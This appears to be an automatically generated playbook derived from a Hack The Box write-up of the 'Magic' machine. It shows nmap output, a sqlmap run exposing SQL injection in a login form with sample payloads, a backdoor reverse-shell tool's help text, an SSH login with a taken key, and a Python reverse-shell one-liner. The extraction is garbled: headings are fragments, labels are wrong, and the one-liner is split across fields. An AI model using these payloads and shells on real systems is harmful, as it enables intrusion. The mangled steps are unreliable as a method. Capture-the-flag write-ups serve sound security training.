# Magic - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8D624DD331E9F0BD`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Magic/magic-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/magic-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Magic - Write-up.

## Concept

Reproduce the documented solution for Magic - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Magic - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- scan be can see only 2 open ports: 80 & 22.
- to quickly identify the injection technique and automate the process.
- this one:
- 2020-08-21

## Tools

nmap, sqlmap, netcat, python, file

## Phases

### recon: scan be can see only 2 open ports: 80 & 22.

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.021s latency).
Not shown: 65533 closed ports
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
2048 06:d4:89:bf:51:f7:fc:0c:f9:08:5e:97:63:64:8d:ca (RSA)
|
256 11:a6:92:98:ce:35:40:c7:29:09:4f:6c:2d:74:aa:66 (ECDSA)
|_ 256 71:05:99:1f:a8:1b:14:d6:03:85:53:f8:78:8e:cb:88 (ED25519)
80/tcp open http
Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Magic Portfolio
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Expected:** # Nmap 7.80 scan initiated Fri Jun 12 13:15:34 2020 as: nmap -sSVC -p- -oA nmap_full
{target_ip}
...
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jun 12 13:16:00 2020 -- 1 IP address (1 host up) scanned in 25.72 seconds

### exploitation: to quickly identify the injection technique and automate the process.

, → , →

**Expected:** $ sqlmap -u http://{target_ip}/login.php --method POST --data
'username=admin&password=<REDACTED_SECRET>' --level 3 --risk 3
...
...
sqlmap identified the following injection point(s) with a total of 628 HTTP(s) requests:
---
Parameter: password (POST)
Type: boolean-based blind
Title: OR boolean-based blind - WHERE or HAVING clause
Payload: username=admin&password=<REDACTED_SECRET>' OR 8380=8380-- HhVJ
...
Parameter: username (POST)
Type: boolean-based blind
Title: OR boolean-based blind - WHERE or HAVING clause
Payload: username=-5412' OR 2974=2974-- buTK&password=<REDACTED_SECRET>
---
there were multiple injection points, please select the one to use for following injections:
[0] place: POST, parameter: username, type: Single quoted string (default)
[1] place: POST, parameter: password, type: Single quoted string
[q] Quit
> 0
[15:38:07] [INFO] testing MySQL
[15:38:07] [INFO] confirming MySQL
[15:38:07] [INFO] the back-end DBMS is MySQL
back-end DBMS: MySQL >= 5.0.0
[15:38:07] [INFO] fetched data logged to text files under
'/home/noraj/.sqlmap/output/{target_ip}'

### analysis: this one:

→ ,

**Expected:** www-data@ubuntu:/var/www/Magic/images/uploads $ :backdoor_reversetcp -h
usage: backdoor_reversetcp [-h] [-shell SHELL] [-no-autonnect] [-vector
{netcat_bsd,netcat,python,devtcp,perl,ruby,telnet,python_pty}] lhost port
...
Execute a reverse TCP shell.
...
positional arguments:
lhost
Local host
port
Port to spawn
...
optional arguments:
-h, --help
show this help message and exit
-shell SHELL
Specify shell
-no-autonnect
Skip autoconnect
-vector {netcat_bsd,netcat,python,devtcp,perl,ruby,telnet,python_pty}

### analysis: 2020-08-21

, →

```python
Your Hardware Enablement Stack (HWE) is supported until April 2023.
Last login: Thu Jul 2 08:19:49 2020 from {target_ip}
theseus@ubuntu:~$
```

**Expected:** $ chmod 600 id_rsa
$ ssh theseus@{target_ip} -i id_rsa
load pubkey "id_rsa": invalid format
Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 5.3.0-42-generic x86_64)
...
* Documentation: https://help.ubuntu.com
* Management:
https://landscape.canonical.com
* Support:
https://ubuntu.com/advantage
...
* Canonical Livepatch is available for installation.
- Reduce system reboots and improve kernel security. Activate at:
https://ubuntu.com/livepatch
...
29 packages can be updated.
0 updates are security updates.
...
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet
connection or proxy settings

### analysis: :

→ , → ,

```python
python3 -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",8888));os.dup2(s.fileno(),0);
```

**Expected:** os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Magic/magic-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/magic-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
